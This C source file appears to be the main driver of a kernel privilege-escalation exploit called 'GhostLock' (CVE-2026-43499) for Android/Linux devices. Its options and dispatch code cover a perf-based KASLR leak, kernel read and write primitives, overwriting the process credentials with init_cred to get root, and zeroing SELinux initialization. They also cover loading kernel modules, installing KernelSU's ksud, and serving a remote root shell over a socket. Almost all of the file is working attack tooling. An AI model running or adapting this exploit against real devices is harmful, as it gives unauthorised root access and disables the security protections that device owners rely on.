#include "common.h"

struct ghostlock_opts g_opts;
uint64_t kaslr_base;
uint64_t kaslr_slide;

static void usage(const char *prog) {
  printf("GhostLock (CVE-2026-43499) GOT-W29 write test\n\n");
  printf("Usage: %s [options]\n\n", prog);
  printf("Modes:\n");
  printf("  (default)             perf-based KASLR leak only\n");
  printf("  --verify-write        pointer-value write test (EDEADLK -> carrier\n"
         "                        -> trigger -> boot_id high-half check)\n");
  printf("  --verify-leaf         leaf zero-write test (boot_id low half := 0)\n");
  printf("  --verify-read         read primitive test (redirect the boot_id\n"
         "                        ctl_table .data pointer, read it back)\n");
  printf("  --verify-all          write + leaf + read + restore\n\n");
  printf("  --restore-bootid      restore boot_id ctl_table.data after a crash\n\n");
  printf("  --escalate            leak our task (perf __schedule) and point its\n"
         "                        real_cred/cred at init_cred; proves getuid()==0\n\n");
  printf("  --insmod PATH         escalate (init_cred: full caps), then\n"
         "                        finit_module PATH in this process\n\n");
  printf("  --simple-root         keep the shell SID, edit our uid/gid, then\n"
         "                        commit a private root cred with setresuid()\n\n");
  printf("  --bench N             N independent single-attempt pointer writes,\n"
         "                        report the success rate\n\n");
  printf("  --harden              leaf-zero panic_on_oops only (risk reduction)\n\n");
  printf("  --selinux-relax       leaf-zero selinux_state.initialized and the AVC\n"
         "                        cache threshold (device side; QEMU has no policy)\n\n");
  printf("  --su-server           escalate, then serve root work on the abstract\n"
         "                        socket @gl_su (mount broker + shell)\n");
  printf("  --su-selftest         escalate + server + client round trip (no shell\n"
         "                        needed: STATUS/GLCAP/GLMOUNT/GLUMOUNT only)\n");
  printf("  --rsh CMD             client side: send CMD (or a GL* directive) to a\n"
         "                        running --su-server and print the reply\n\n");
  printf("  --rsh-shell           attach an interactive root shell to --su-server\n"
         "                        usage: adb shell -t ... --rsh-shell\n\n");
  printf("Options:\n");
  printf("  --kaslr-base ADDR     use ADDR as runtime _stext (skip perf; QEMU/nokaslr)\n");
  printf("  --fake-lock-addr ADDR private zero-filled fake-lock page\n");
  printf("  --fake-lock-window    place fake lock in the MCAST stack window\n");
  printf("  --do-futex-waiter-off N waiter offset from sampled do_futex SP (default 0xc0)\n");
  printf("  --waiter-task-own     use the perf-leaked waiter task in the fake waiter\n");
  printf("  --log-file PATH       persistent log file (default /data/local/tmp/ghostlock.log)\n");
  printf("  --attempts N          max write-test attempts (default 20)\n");
  printf("  --wait-seconds N      FUTEX_WAIT_REQUEUE_PI timeout (default 2)\n");
  printf("  --leak-timeout N      extra seconds allowed for waiter perf leak (default 60)\n");
  printf("  --requeue-ms N        delay before CMP_REQUEUE_PI (default 30)\n");
  printf("  --no-rt               keep the waiter on CFS (default: SCHED_FIFO 99)\n");
  printf("  --rt-prio N           waiter SCHED_FIFO priority (default 99)\n");
  printf("  --probe-cycle         value-based PI cycle (required on kernel.patched/QEMU)\n");
  printf("  --noconsume           encode the payload but skip the trigger walk\n");
  printf("  --hold                SIGSTOP the child after the attempt (no exit walk)\n");
  printf("  --detach              leave the child paused forever\n");
  printf("  --fsync               fsync the log on final-result lines\n");
  printf("  --shell PATH          shell used by the su server (default /system/bin/sh)\n");
  printf("  --serve-count N       stop serving after N requests (0 = unlimited)\n");
  printf("  --slot-file PATH      fake-lock slot ledger (default /data/local/tmp/gl.slot;\n"
         "                        \"\" disables the cross-process accounting)\n");
  printf("  -h, --help            this help\n");
}

static const char *opt_value(int argc, char **argv, int *i) {
  if (*i + 1 >= argc) {
    fprintf(stderr, "missing value for %s\n", argv[*i]);
    return NULL;
  }
  return argv[++(*i)];
}

static int parse_int(const char *s, int *out) {
  char *end = NULL;
  errno = 0;
  long v = strtol(s, &end, 0);
  if (errno || end == s || *end || v < -2147483648L || v > 2147483647L) {
    return 0;
  }
  *out = (int)v;
  return 1;
}

static int parse_u64(const char *s, uint64_t *out) {
  char *end = NULL;
  errno = 0;
  unsigned long long v = strtoull(s, &end, 0);
  if (errno || end == s || *end) {
    return 0;
  }
  *out = (uint64_t)v;
  return 1;
}

/* --insmod: read the module image while the shell SID is still current
   (after escalate the cred is init_cred -> u:r:kernel:s0 and SELinux denies
   using shell-labelled fds/paths).  The load itself uses init_module(buf,
   len, "") which needs no fd. */
#ifndef __NR_init_module
#define __NR_init_module 105
#endif
static void *insmod_read_file(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY);
  if (fd < 0) {
    pr_warning("insmod: open %s errno=%d\n", path, errno);
    return NULL;
  }
  struct stat st;
  if (fstat(fd, &st) != 0 || st.st_size <= 0) {
    pr_warning("insmod: stat %s errno=%d\n", path, errno);
    close(fd);
    return NULL;
  }
  size_t len = (size_t)st.st_size;
  unsigned char *buf = malloc(len);
  if (!buf) {
    close(fd);
    return NULL;
  }
  size_t got = 0;
  while (got < len) {
    ssize_t n = read(fd, buf + got, len - got);
    if (n <= 0) {
      break;
    }
    got += (size_t)n;
  }
  close(fd);
  if (got != len) {
    pr_warning("insmod: short read %zu/%zu\n", got, len);
    free(buf);
    return NULL;
  }
  *out_len = len;
  return buf;
}

static int insmod_init_module(void *buf, size_t len) {
  errno = 0;
  long rc = syscall(__NR_init_module, buf, len, "");
  int e = errno;
  /* After the escalate the cred is init_cred -> u:r:kernel:s0 and SELinux
     denies using the shell-labelled log/stdout fds.  The process name (comm)
     is still visible in ps, so encode the result there. */
  char nm[16];
  if (rc == 0) {
    snprintf(nm, sizeof(nm), "gl_ok");
    (void)prctl(PR_SET_NAME, nm, 0, 0, 0);
    return 1;
  }
  snprintf(nm, sizeof(nm), "gl_e%d", e);
  (void)prctl(PR_SET_NAME, nm, 0, 0, 0);
  return 0;
}

/* Runs right after init_module while selinux_state.initialized is still 0
   (allow-all) and our cred is uid 0 (from slide_run_ksu_cred_prep), so the
   root-only /data/adb can be written: install ksud where the kernel module
   expects it (KSUD_PATH /data/adb/ksud). */
static void ksu_install_ksud(void) {
  static const char *src = "/data/local/tmp/ksud332b";
  static const char *dst = "/data/adb/ksud";
  (void)mkdir("/data/adb", 0700);
  (void)mkdir("/data/adb/ksu", 0700);
  (void)mkdir("/data/adb/ksu/bin", 0700);
  int in = open(src, O_RDONLY);
  if (in < 0) {
    pr_warning("ksuinstall: open %s errno=%d\n", src, errno);
    return;
  }
  int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0755);
  if (out < 0) {
    pr_warning("ksuinstall: open %s errno=%d\n", dst, errno);
    close(in);
    return;
  }
  char buf[65536];
  size_t total = 0;
  ssize_t n;
  int okcopy = 1;
  while ((n = read(in, buf, sizeof(buf))) > 0) {
    ssize_t off = 0;
    while (off < n) {
      ssize_t w = write(out, buf + off, (size_t)(n - off));
      if (w <= 0) {
        okcopy = 0;
        break;
      }
      off += w;
    }
    if (!okcopy) break;
    total += (size_t)n;
  }
  close(in);
  close(out);
  (void)chmod(dst, 0755);
  if (okcopy) {
    pr_success("ksuinstall: %s -> %s (%zu bytes)\n", src, dst, total);
  } else {
    pr_warning("ksuinstall: copy failed after %zu bytes errno=%d\n", total,
               errno);
  }
}

int run_exploit(int argc, char **argv) {
  /* defaults */
  g_opts.kaslr_base = 0;
  g_opts.fake_lock_addr = 0;
  g_opts.do_futex_waiter_off = 0xc0;
  g_opts.log_file = "/data/local/tmp/ghostlock.log";
  g_opts.attempts = 20;
  g_opts.wait_seconds = 2;
  g_opts.leak_timeout_seconds = 60;
  g_opts.requeue_ms = 30;
  g_opts.rt_prio = 99;
  g_opts.probe_cycle = 0;
  g_opts.fake_lock_window = 0;
  g_opts.waiter_task_own = 0;
  g_opts.noconsume = 0;
  g_opts.hold = 0;
  g_opts.detach = 0;
  g_opts.fsync = 0;
  g_opts.verify_write = 0;
  g_opts.verify_leaf = 0;
  g_opts.verify_read = 0;
  g_opts.verify_all = 0;
  g_opts.restore_bootid = 0;
  g_opts.escalate = 0;
  g_opts.insmod_path = NULL;
  g_opts.simple_root = 0;
  g_opts.bench = 0;
  g_opts.harden = 0;
  g_opts.selinux_relax = 0;
  g_opts.su_server = 0;
  g_opts.su_selftest = 0;
  g_opts.serve_count = 0;
  g_opts.rsh_cmd = NULL;
  g_opts.rsh_shell = 0;
  g_opts.shell_path = NULL;
  g_opts.slot_file = NULL;

  for (int i = 1; i < argc; i++) {
    const char *a = argv[i];
    const char *v = NULL;
    if (!strcmp(a, "-h") || !strcmp(a, "--help")) {
      usage(argv[0]);
      return 0;
    } else if (!strcmp(a, "--kaslr-base")) {
      if (!(v = opt_value(argc, argv, &i)) || !parse_u64(v, &g_opts.kaslr_base)) {
        fprintf(stderr, "invalid --kaslr-base value\n");
        return 2;
      }
    } else if (!strcmp(a, "--fake-lock-addr")) {
      if (!(v = opt_value(argc, argv, &i)) ||
          !parse_u64(v, &g_opts.fake_lock_addr) ||
          (g_opts.fake_lock_addr & 0x1f)) {
        fprintf(stderr, "invalid --fake-lock-addr value (must be 32-byte aligned)\n");
        return 2;
      }
    } else if (!strcmp(a, "--fake-lock-window")) {
      g_opts.fake_lock_window = 1;
    } else if (!strcmp(a, "--do-futex-waiter-off")) {
      if (!(v = opt_value(argc, argv, &i)) ||
          !parse_u64(v, &g_opts.do_futex_waiter_off) ||
          (g_opts.do_futex_waiter_off & 0x7)) {
        fprintf(stderr, "invalid --do-futex-waiter-off value (must be 8-byte aligned)\n");
        return 2;
      }
    } else if (!strcmp(a, "--waiter-task-own")) {
      g_opts.waiter_task_own = 1;
    } else if (!strcmp(a, "--log-file")) {
      if (!(v = opt_value(argc, argv, &i))) {
        return 2;
      }
      g_opts.log_file = v;
    } else if (!strcmp(a, "--attempts")) {
      if (!(v = opt_value(argc, argv, &i)) || !parse_int(v, &g_opts.attempts) ||
          g_opts.attempts < 1) {
        fprintf(stderr, "invalid --attempts value\n");
        return 2;
      }
    } else if (!strcmp(a, "--wait-seconds")) {
      if (!(v = opt_value(argc, argv, &i)) || !parse_int(v, &g_opts.wait_seconds) ||
          g_opts.wait_seconds < 1) {
        fprintf(stderr, "invalid --wait-seconds value\n");
        return 2;
      }
    } else if (!strcmp(a, "--leak-timeout")) {
      if (!(v = opt_value(argc, argv, &i)) ||
          !parse_int(v, &g_opts.leak_timeout_seconds) ||
          g_opts.leak_timeout_seconds < 0) {
        fprintf(stderr, "invalid --leak-timeout value\n");
        return 2;
      }
    } else if (!strcmp(a, "--requeue-ms")) {
      if (!(v = opt_value(argc, argv, &i)) || !parse_int(v, &g_opts.requeue_ms) ||
          g_opts.requeue_ms < 0) {
        fprintf(stderr, "invalid --requeue-ms value\n");
        return 2;
      }
    } else if (!strcmp(a, "--no-rt")) {
      g_opts.rt_prio = 0;
    } else if (!strcmp(a, "--rt-prio")) {
      if (!(v = opt_value(argc, argv, &i)) || !parse_int(v, &g_opts.rt_prio) ||
          g_opts.rt_prio < 1 || g_opts.rt_prio > 99) {
        fprintf(stderr, "invalid --rt-prio value (1..99)\n");
        return 2;
      }
    } else if (!strcmp(a, "--probe-cycle")) {
      g_opts.probe_cycle = 1;
    } else if (!strcmp(a, "--noconsume")) {
      g_opts.noconsume = 1;
    } else if (!strcmp(a, "--hold")) {
      g_opts.hold = 1;
    } else if (!strcmp(a, "--detach")) {
      g_opts.detach = 1;
    } else if (!strcmp(a, "--fsync")) {
      g_opts.fsync = 1;
    } else if (!strcmp(a, "--verify-write")) {
      g_opts.verify_write = 1;
    } else if (!strcmp(a, "--verify-leaf")) {
      g_opts.verify_leaf = 1;
    } else if (!strcmp(a, "--verify-read")) {
      g_opts.verify_read = 1;
    } else if (!strcmp(a, "--verify-all")) {
      g_opts.verify_all = 1;
    } else if (!strcmp(a, "--restore-bootid")) {
      g_opts.restore_bootid = 1;
    } else if (!strcmp(a, "--escalate")) {
      g_opts.escalate = 1;
    } else if (!strcmp(a, "--insmod")) {
      if (!(v = opt_value(argc, argv, &i))) {
        return 2;
      }
      g_opts.insmod_path = v;
    } else if (!strcmp(a, "--simple-root")) {
      g_opts.simple_root = 1;
    } else if (!strcmp(a, "--bench")) {
      if (!(v = opt_value(argc, argv, &i)) || !parse_int(v, &g_opts.bench) ||
          g_opts.bench < 1) {
        fprintf(stderr, "invalid --bench value\n");
        return 2;
      }
    } else if (!strcmp(a, "--harden")) {
      g_opts.harden = 1;
    } else if (!strcmp(a, "--selinux-relax")) {
      g_opts.selinux_relax = 1;
    } else if (!strcmp(a, "--su-server")) {
      g_opts.su_server = 1;
    } else if (!strcmp(a, "--su-selftest")) {
      g_opts.su_selftest = 1;
    } else if (!strcmp(a, "--serve-count")) {
      if (!(v = opt_value(argc, argv, &i)) ||
          !parse_int(v, &g_opts.serve_count) || g_opts.serve_count < 0) {
        fprintf(stderr, "invalid --serve-count value\n");
        return 2;
      }
    } else if (!strcmp(a, "--rsh")) {
      if (!(v = opt_value(argc, argv, &i))) {
        return 2;
      }
      g_opts.rsh_cmd = v;
    } else if (!strcmp(a, "--rsh-shell")) {
      g_opts.rsh_shell = 1;
    } else if (!strcmp(a, "--shell")) {
      if (!(v = opt_value(argc, argv, &i))) {
        return 2;
      }
      g_opts.shell_path = v;
    } else if (!strcmp(a, "--slot-file")) {
      if (!(v = opt_value(argc, argv, &i))) {
        return 2;
      }
      g_opts.slot_file = v;
    } else {
      fprintf(stderr, "unknown option: %s\n", a);
      usage(argv[0]);
      return 2;
    }
  }

  ghostlock_log_init(g_opts.log_file, g_opts.fsync);
  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();

  /* Client modes do not need the kernel base.  Dispatch before perf so an
   * interactive shell connects immediately instead of waiting for KASLR. */
  if (g_opts.rsh_shell) {
    return su_run_shell_client() ? 0 : 2;
  }
  if (g_opts.rsh_cmd) {
    return su_run_client(g_opts.rsh_cmd) ? 0 : 2;
  }

  if (!init_runtime_cpu()) {
    pr_error("runtime performance CPU detection failed errno=%d\n", errno);
  }
  log_startup_context();
  pin_to_core(CORE);

  /* KASLR first (perf_event_open works from an untrusted shell).  --kaslr-base
     overrides it for QEMU/research (TCG does not sample; nokaslr ->
     KIMAGE_STEXT_LINK). */
  uint64_t stext = g_opts.kaslr_base;
  if (!stext) {
    for (int p = 0; p < 5 && !stext; p++) {
      stext = perf_leak_stext();
    }
  }
  if (!stext) {
    pr_error("perf KASLR leak failed\n");
  }
  kaslr_base = stext;
  /* perf returns the runtime _stext (= _text + 0x800 + slide).  The slide must
     be anchored on _stext: subtracting KIMAGE_TEXT_BASE would leave the 0x800
     behind and shift every kimage target (boot_id, fake_lock, ...). */
  kaslr_slide = kaslr_base - KIMAGE_STEXT_LINK;
  pr_success("perf-kaslr base=%016llx slide=%016llx\n",
             (unsigned long long)kaslr_base,
             (unsigned long long)kaslr_slide);

  int ok;
  if (g_opts.su_selftest) {
    ok = su_run_selftest();
  } else if (g_opts.su_server) {
    ok = su_run_server();
  } else if (g_opts.selinux_relax) {
    ok = slide_run_selinux_relax();
  } else if (g_opts.bench) {
    ok = slide_run_bench(g_opts.bench);
  } else if (g_opts.harden) {
    ok = slide_run_harden();
  } else if (g_opts.simple_root) {
    ok = slide_run_simple_root();
  } else if (g_opts.insmod_path) {
    size_t insmod_len = 0;
    void *insmod_buf = insmod_read_file(g_opts.insmod_path, &insmod_len);
    if (!insmod_buf) {
      pr_warning("insmod: cannot read %s\n", g_opts.insmod_path);
      return 2;
    }
    /* sigoff first (shell SID: the child can log); then escalate, after
       which the process is u:r:kernel:s0 and must not touch shell fds. */
    (void)slide_run_insmod_prep();
    ok = slide_run_ksu_cred_prep();
    if (ok) {
      ok = insmod_init_module(insmod_buf, insmod_len);
      if (ok) {
        ksu_install_ksud();
        /* restore selinux_state.initialized = 1 right away: zygote dies on
           the next app fork while it is 0. */
        (void)slide_run_selinux_restore();
      }
    }
    /* Same as su_run_server: never exit after escalate (the exit-time futex
       walk can panic on stale overlay state).  Park instead. */
    pr_info("insmod: parking (no exit walk)\n");
    fflush(NULL);
    for (;;) {
      pause();
    }
  } else if (g_opts.escalate) {
    ok = slide_run_escalate();
  } else if (g_opts.verify_all) {
    ok = slide_run_verify_all();
  } else if (g_opts.restore_bootid) {
    ok = slide_run_restore_bootid();
  } else if (g_opts.verify_leaf) {
    ok = slide_run_leaf_test();
  } else if (g_opts.verify_read) {
    ok = slide_run_read_test();
  } else if (g_opts.verify_write) {
    ok = slide_run_write_test();
  } else {
    pr_info("KASLR OK; stopping (--verify-write/--verify-all to run tests)\n");
    return 0;
  }
  return ok ? 0 : 2;
}
